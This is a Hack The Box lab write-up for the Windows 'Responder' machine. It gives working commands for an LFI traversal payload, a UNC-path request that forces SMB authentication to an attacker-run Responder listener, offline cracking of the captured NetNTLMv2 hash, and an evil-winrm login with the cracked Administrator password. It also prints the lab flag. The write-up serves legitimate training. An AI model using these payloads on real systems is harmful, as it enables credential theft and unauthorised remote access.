# 🔐 Hack The Box – Responder Writeup

![Hack The Box](https://img.shields.io/badge/Hack%20The%20Box-Responder-green?style=for-the-badge&logo=hackthebox)
![OS](https://img.shields.io/badge/OS-Windows-blue?style=for-the-badge)
![Difficulty](https://img.shields.io/badge/Difficulty-Very%20Easy-brightgreen?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Pwned-success?style=for-the-badge)

## 📌 Machine Information

| Category | Details |
|---|---|
| Machine Name | Responder |
| Platform | Hack The Box |
| Operating System | Windows |
| Difficulty | Very Easy |
| IP Address | Dynamic HTB target |
| Domain | unika.htb |
| Open Ports | 80, 5985 |
| Main Vulnerability | Local File Inclusion (LFI) |
| Attack Technique | NetNTLMv2 Hash Capture |
| Tools Used | Nmap, Responder, John the Ripper, Evil-WinRM |
| Status | Pwned ✅ |

## 🎯 Introduction

Responder is a Windows-based machine from Hack The Box Starting Point.

This machine focuses on exploiting a Local File Inclusion (LFI) vulnerability in a PHP-based website to capture a Windows NetNTLMv2 challenge-response using the Responder tool.

After capturing the authentication challenge, John the Ripper is used to recover the Administrator password. The recovered credentials are then used to access the Windows machine remotely through Evil-WinRM.

## 1. 🔍 Enumeration

First, perform a full TCP port scan using Nmap to identify open ports and running services.

```bash
nmap -p- --min-rate 1000 -sV <TARGET_IP>
```

### Open Ports

| Port | Service | Description |
|---|---|---|
| 80 | HTTP | Apache Web Server |
| 5985 | WinRM | Windows Remote Management |

**Observations:**
- Port 80 is running an Apache web server.
- Port 5985 is running Windows Remote Management (WinRM).
- The target operating system is Windows.

WinRM can provide remote PowerShell access when valid credentials are available.

## 2. 🌐 Website Enumeration

Open the target IP address in Firefox.

The website redirects to:

```text
http://unika.htb
```

This indicates that the web server uses name-based virtual hosting.

Add the domain to the Kali Linux hosts file.

```bash
echo "<TARGET_IP> unika.htb" | sudo tee -a /etc/hosts
```

Now access the website:

```text
http://unika.htb
```

The website contains a language selection option.

When switching the language to French, the URL changes to:

```text
http://unika.htb/index.php?page=french.html
```

**Observation:**

The `page` parameter dynamically loads different website pages. This could potentially lead to a Local File Inclusion vulnerability if user input is not properly validated.

## 3. 📂 Local File Inclusion (LFI)

Local File Inclusion occurs when a web application allows users to include local files through an input parameter without proper validation.

To test the vulnerability, attempt to access the Windows hosts file.

```text
http://unika.htb/index.php?page=../../../../../../../../windows/system32/drivers/etc/hosts
```

The server successfully displays the contents of the Windows hosts file.

**Result:** Local File Inclusion vulnerability confirmed.

The vulnerability exists because the application does not properly sanitize the `page` parameter before processing the file inclusion.

## 4. 🎯 Capturing NetNTLMv2 Using Responder

Since the target is a Windows machine, we can use the SMB protocol to trigger an authentication request from the target to our attacker machine.

First, identify the network interface.

```bash
ifconfig
```

Find your HTB VPN IP address.

Start Responder on the VPN interface:

```bash
sudo responder -I tun0
```

Responder listens for authentication requests and provides an SMB service.

Now trigger an SMB request through the vulnerable page parameter.

```text
http://unika.htb/?page=//<YOUR_VPN_IP>/somefile
```

Replace `<YOUR_VPN_IP>` with your Kali VPN IP address.

When the Windows server attempts to access the SMB resource, it initiates NTLM authentication with our machine.

Responder captures the NetNTLMv2 challenge-response.

**Result:** Successfully captured the Administrator account's NetNTLMv2 challenge-response.

## 5. 🔓 Cracking the NetNTLMv2 Challenge

Save the captured NetNTLMv2 challenge-response into a file named:

```text
hash.txt
```

Use John the Ripper with the RockYou wordlist.

```bash
john -w=/usr/share/wordlists/rockyou.txt hash.txt
```

To display the recovered password:

```bash
john --show hash.txt
```

**Recovered Credentials:**

| Field | Value |
|---|---|
| Username | Administrator |
| Password | badminton |

The password was successfully recovered using dictionary-based password cracking.

## 6. 🖥️ Gaining Access Through WinRM

During the initial enumeration, port 5985 was identified as running WinRM.

We can use Evil-WinRM to establish a remote PowerShell session using the recovered credentials.

```bash
evil-winrm -i <TARGET_IP> -u administrator -p 'badminton'
```

After successful authentication, we obtain a remote PowerShell shell on the Windows machine.

**Result:** Successfully gained Administrator access.

## 7. 🚩 Finding the Flag

After gaining access, navigate to Mike's Desktop directory.

```powershell
cd C:\Users\mike\Desktop
```

List the directory contents:

```powershell
dir
```

The `flag.txt` file is present.

Read the flag:

```powershell
type flag.txt
```

### 🏆 Flag

```text
ea81b7afddd03efaa0945333ed147fac
```

**Result:** Successfully retrieved the flag! 🎉

## 8. 🧠 Key Learnings

Through this machine, I learned:

- Performing full TCP port scanning using Nmap.
- Understanding name-based virtual hosting.
- Configuring domain resolution using `/etc/hosts`.
- Identifying and exploiting Local File Inclusion vulnerabilities.
- Understanding Windows file paths and directory traversal.
- Learning about SMB authentication.
- Understanding NTLM and NetNTLMv2 challenge-response authentication.
- Capturing NetNTLMv2 authentication challenges using Responder.
- Cracking password hashes using John the Ripper.
- Understanding Windows Remote Management (WinRM).
- Establishing remote Windows sessions using Evil-WinRM.

## 9. 🛠️ Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Network scanning and service enumeration |
| Firefox | Website enumeration |
| Responder | NetNTLMv2 capture |
| John the Ripper | Password cracking |
| RockYou | Password wordlist |
| Evil-WinRM | Remote Windows access |
| Kali Linux | Penetration testing environment |

## 10. 🏁 Conclusion

The Responder machine demonstrates how a simple Local File Inclusion vulnerability can lead to Windows credential exposure.

By exploiting the vulnerable `page` parameter, I triggered SMB authentication from the Windows server and captured its NetNTLMv2 challenge-response using Responder.

After recovering the Administrator password with John the Ripper, I used Evil-WinRM to gain remote access and successfully retrieve the flag.

This machine helped strengthen my understanding of web vulnerabilities, Windows authentication, credential attacks, and remote administration.

---

## 🏆 HTB Achievement

**Machine:** Responder

**Status:** Pwned ✅

[View My Hack The Box Responder Achievement](https://labs.hackthebox.com/achievement/machine/2309631/461)

<img width="1917" height="1046" alt="image" src="https://github.com/user-attachments/assets/12871438-3817-436e-9652-e0fb116654e0" />

<img width="1917" height="937" alt="image" src="https://github.com/user-attachments/assets/9d91c861-6b29-48e3-8d6f-0a72d794be0b" />

<img width="1907" height="1031" alt="image" src="https://github.com/user-attachments/assets/23b70ce4-5120-47e8-840d-4fada08ee436" />

<img width="1917" height="1011" alt="image" src="https://github.com/user-attachments/assets/b854b67c-4bab-41cb-b9b8-8f154eed1e1d" />

---

*Documented as part of my Hack The Box hands-on cybersecurity learning journey.*

**Author:** Ajay M

**GitHub:** [htbajay-art](https://github.com/htbajay-art)

**Disclaimer:** This writeup is intended for educational purposes and authorized cybersecurity labs only.
